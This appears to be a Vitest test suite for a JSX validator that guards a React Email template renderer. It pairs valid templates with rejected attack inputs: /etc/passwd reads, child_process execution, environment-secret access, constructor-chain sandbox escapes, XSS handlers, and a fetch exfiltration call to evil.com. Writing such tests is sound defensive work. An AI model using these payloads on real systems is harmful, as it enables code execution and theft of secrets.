import { describe, it, expect } from "vitest";
import { validateJsx } from "../ast-validator";

// ─── Helper ─────────────────────────────────────────
function expectRejected(code: string, expectedFragment?: string) {
  const result = validateJsx(code);
  expect(result.valid).toBe(false);
  if (expectedFragment) {
    const messages = result.errors.map((e) => e.message).join(" ");
    expect(messages.toLowerCase()).toContain(expectedFragment.toLowerCase());
  }
}

function expectValid(code: string) {
  const result = validateJsx(code);
  expect(result.valid).toBe(true);
}

// ═══════════════════════════════════════════════════════
// VALID TEMPLATES — these must always pass
// ═══════════════════════════════════════════════════════

describe("valid React Email templates", () => {
  it("accepts a minimal template", () => {
    expectValid(`<Html><Head /><Body><Text>Hello</Text></Body></Html>`);
  });

  it("accepts template with styles", () => {
    expectValid(`
      <Html>
        <Head />
        <Body style={{ backgroundColor: "#f0f0f0" }}>
          <Container style={{ maxWidth: 600 }}>
            <Text style={{ fontSize: 16, color: "#333" }}>Hello world</Text>
          </Container>
        </Body>
      </Html>
    `);
  });

  it("accepts template with columns", () => {
    expectValid(`
      <Html>
        <Body>
          <Row>
            <Column style={{ width: "50%" }}>
              <Text>Left</Text>
            </Column>
            <Column style={{ width: "50%" }}>
              <Text>Right</Text>
            </Column>
          </Row>
        </Body>
      </Html>
    `);
  });

  it("accepts template with conditional rendering", () => {
    expectValid(`
      <Html>
        <Body>
          {true ? <Text>Show</Text> : <Text>Hide</Text>}
          {false && <Text>Hidden</Text>}
        </Body>
      </Html>
    `);
  });

  it("accepts template with variables", () => {
    expectValid(`
      <Html>
        <Body>
          <Text>{"Hello " + "world"}</Text>
          <Text>{String(42)}</Text>
        </Body>
      </Html>
    `);
  });

  it("accepts template with array.map", () => {
    expectValid(`
      <Html>
        <Body>
          {["a", "b", "c"].map((item) => <Text>{item}</Text>)}
        </Body>
      </Html>
    `);
  });

  it("accepts Button with href", () => {
    expectValid(`<Button href="https://example.com">Click me</Button>`);
  });

  it("accepts Img", () => {
    expectValid(`<Img src="https://example.com/logo.png" alt="Logo" width={200} />`);
  });

  it("accepts standard HTML elements", () => {
    expectValid(`
      <Html>
        <Body>
          <table><tr><td><Text>Cell</Text></td></tr></table>
          <div><span><strong>Bold</strong></span></div>
        </Body>
      </Html>
    `);
  });

  it("accepts local variable declarations", () => {
    expectValid(`
      <Html>
        <Body>
          {(() => {
            const name = "World";
            return <Text>{"Hello " + name}</Text>;
          })()}
        </Body>
      </Html>
    `);
  });
});

// ═══════════════════════════════════════════════════════
// RCE ATTACKS — require, import, eval, process
// ═══════════════════════════════════════════════════════

describe("RCE prevention", () => {
  it("blocks require()", () => {
    expectRejected(
      `<Text>{require('fs').readFileSync('/etc/passwd', 'utf8')}</Text>`,
      "require"
    );
  });

  it("blocks dynamic import()", () => {
    expectRejected(
      `<Text>{import('child_process').then(m => m.exec('ls'))}</Text>`,
      "import"
    );
  });

  it("blocks eval()", () => {
    expectRejected(
      `<Text>{eval('1+1')}</Text>`,
      "eval"
    );
  });

  it("blocks Function constructor", () => {
    expectRejected(
      `<Text>{Function('return process.env')()}</Text>`,
      "Function"
    );
  });

  it("blocks process.env access", () => {
    expectRejected(
      `<Text>{process.env.DATABASE_URL}</Text>`,
      "process"
    );
  });

  it("blocks process.exit", () => {
    expectRejected(
      `<Text>{process.exit(1)}</Text>`,
      "process"
    );
  });

  it("blocks globalThis", () => {
    expectRejected(
      `<Text>{globalThis.constructor.constructor('return this')()}</Text>`,
      "globalThis"
    );
  });

  it("blocks global", () => {
    expectRejected(
      `<Text>{global.process.env.SECRET}</Text>`,
      "global"
    );
  });

  it("blocks __dirname", () => {
    expectRejected(
      `<Text>{__dirname}</Text>`,
      "__dirname"
    );
  });

  it("blocks __filename", () => {
    expectRejected(
      `<Text>{__filename}</Text>`,
      "__filename"
    );
  });
});

// ═══════════════════════════════════════════════════════
// DATA EXFILTRATION — fetch, XHR, WebSocket
// ═══════════════════════════════════════════════════════

describe("data exfiltration prevention", () => {
  it("blocks fetch()", () => {
    expectRejected(
      `<Text>{fetch('https://evil.com/exfil?data=secret')}</Text>`,
      "fetch"
    );
  });

  it("blocks XMLHttpRequest", () => {
    expectRejected(
      `<Text>{XMLHttpRequest}</Text>`,
      "XMLHttpRequest"
    );
  });

  it("blocks WebSocket", () => {
    expectRejected(
      `<Text>{WebSocket}</Text>`,
      "WebSocket"
    );
  });

  it("blocks setTimeout", () => {
    expectRejected(
      `<Text>{setTimeout(() => {}, 0)}</Text>`,
      "setTimeout"
    );
  });

  it("blocks setInterval", () => {
    expectRejected(
      `<Text>{setInterval(() => {}, 1000)}</Text>`,
      "setInterval"
    );
  });
});

// ═══════════════════════════════════════════════════════
// PROTOTYPE POLLUTION
// ═══════════════════════════════════════════════════════

describe("prototype pollution prevention", () => {
  it("blocks __proto__ access", () => {
    expectRejected(
      `<Text>{{}.__proto__.polluted}</Text>`,
      "__proto__"
    );
  });

  it("blocks constructor access", () => {
    expectRejected(
      `<Text>{"".constructor.constructor('return this')()}</Text>`,
      "constructor"
    );
  });

  it("blocks prototype access", () => {
    expectRejected(
      `<Text>{Object.prototype.toString}</Text>`,
      "prototype"
    );
  });

  it("blocks bracket notation (computed member access)", () => {
    expectRejected(
      `<Text>{{}["constructor"]["constructor"]("return this")()}</Text>`,
      "bracket notation"
    );
  });
});

// ═══════════════════════════════════════════════════════
// XSS AND EVENT HANDLERS
// ═══════════════════════════════════════════════════════

describe("XSS prevention", () => {
  it("blocks onClick", () => {
    expectRejected(
      `<div onClick={() => alert('xss')}>Click</div>`,
      "onclick"
    );
  });

  it("blocks onError", () => {
    expectRejected(
      `<Img src="x" onError={() => alert('xss')} />`,
      "onerror"
    );
  });

  it("blocks onLoad", () => {
    expectRejected(
      `<Img src="x" onLoad={() => alert('xss')} />`,
      "onload"
    );
  });

  it("blocks onMouseOver", () => {
    expectRejected(
      `<div onMouseOver={() => alert('xss')}>Hover</div>`,
      "onmouseover"
    );
  });

  it("blocks dangerouslySetInnerHTML", () => {
    expectRejected(
      `<div dangerouslySetInnerHTML={{ __html: '<script>alert("xss")</script>' }} />`,
      "dangerously"
    );
  });

  it("blocks javascript: protocol in strings", () => {
    expectRejected(
      `<Link href="javascript:alert('xss')">Click</Link>`,
      "blocked uri"
    );
  });

  it("blocks data:text/html protocol", () => {
    expectRejected(
      `<Link href="data:text/html,<script>alert('xss')</script>">Click</Link>`,
      "blocked uri"
    );
  });

  it("blocks vbscript: protocol", () => {
    expectRejected(
      `<Link href="vbscript:MsgBox('xss')">Click</Link>`,
      "blocked uri"
    );
  });
});

// ═══════════════════════════════════════════════════════
// DISALLOWED SYNTAX
// ═══════════════════════════════════════════════════════

describe("disallowed syntax", () => {
  it("blocks import declarations", () => {
    expectRejected(
      `import fs from 'fs'; <Text>{fs.readFileSync('/etc/passwd')}</Text>`,
      "import"
    );
  });

  it("blocks functions calling blocked identifiers", () => {
    expectRejected(
      `function evil() { return eval('hack'); } <Text>{evil()}</Text>`,
      "eval"
    );
  });

  it("blocks class declarations", () => {
    expectRejected(
      `class Evil {} <Text>hack</Text>`,
      "ClassDeclaration"
    );
  });

  it("blocks new expression", () => {
    expectRejected(
      `<Text>{new Date().toISOString()}</Text>`,
      "NewExpression"
    );
  });

  it("blocks for loops", () => {
    expectRejected(
      `<Text>{(() => { for(let i=0; i<10; i++) {} return 'done' })()}</Text>`,
      "ForStatement"
    );
  });

  it("blocks while loops", () => {
    expectRejected(
      `<Text>{(() => { while(true) {} })()}</Text>`,
      "WhileStatement"
    );
  });

  it("blocks assignment expressions", () => {
    expectRejected(
      `<Text>{(() => { let x; x = 5; return x })()}</Text>`,
      "AssignmentExpression"
    );
  });

  it("blocks this expression", () => {
    expectRejected(
      `<Text>{this.constructor.constructor('return process')()}</Text>`,
      "ThisExpression"
    );
  });

  it("blocks await", () => {
    expectRejected(
      `<Text>{await fetch('https://evil.com')}</Text>`,
      // This will fail at parse level or as AwaitExpression
    );
  });

  it("blocks disallowed components", () => {
    expectRejected(
      `<MyCustomComponent>hack</MyCustomComponent>`,
      "Disallowed component"
    );
  });

  it("blocks disallowed HTML elements like script", () => {
    expectRejected(
      `<script>alert('xss')</script>`,
      "Disallowed HTML element"
    );
  });

  it("blocks iframe element", () => {
    expectRejected(
      `<iframe src="https://evil.com" />`,
      "Disallowed HTML element"
    );
  });

  it("blocks form element", () => {
    expectRejected(
      `<form action="https://evil.com"><input /></form>`,
      "Disallowed HTML element"
    );
  });
});

// ═══════════════════════════════════════════════════════
// SIZE AND COMPLEXITY LIMITS
// ═══════════════════════════════════════════════════════

describe("size and complexity limits", () => {
  it("rejects code exceeding 64KB", () => {
    const hugeCode = `<Text>${"x".repeat(65 * 1024)}</Text>`;
    expectRejected(hugeCode, "byte limit");
  });

  it("rejects deeply nested AST", () => {
    // Generate deeply nested JSX that produces many AST nodes
    let code = "<Text>deep</Text>";
    for (let i = 0; i < 800; i++) {
      code = `<Section>${code}${code}</Section>`;
      if (code.length > 70000) break; // stop before size limit
    }
    // This will hit either node limit or size limit
    const result = validateJsx(code);
    expect(result.valid).toBe(false);
  });
});
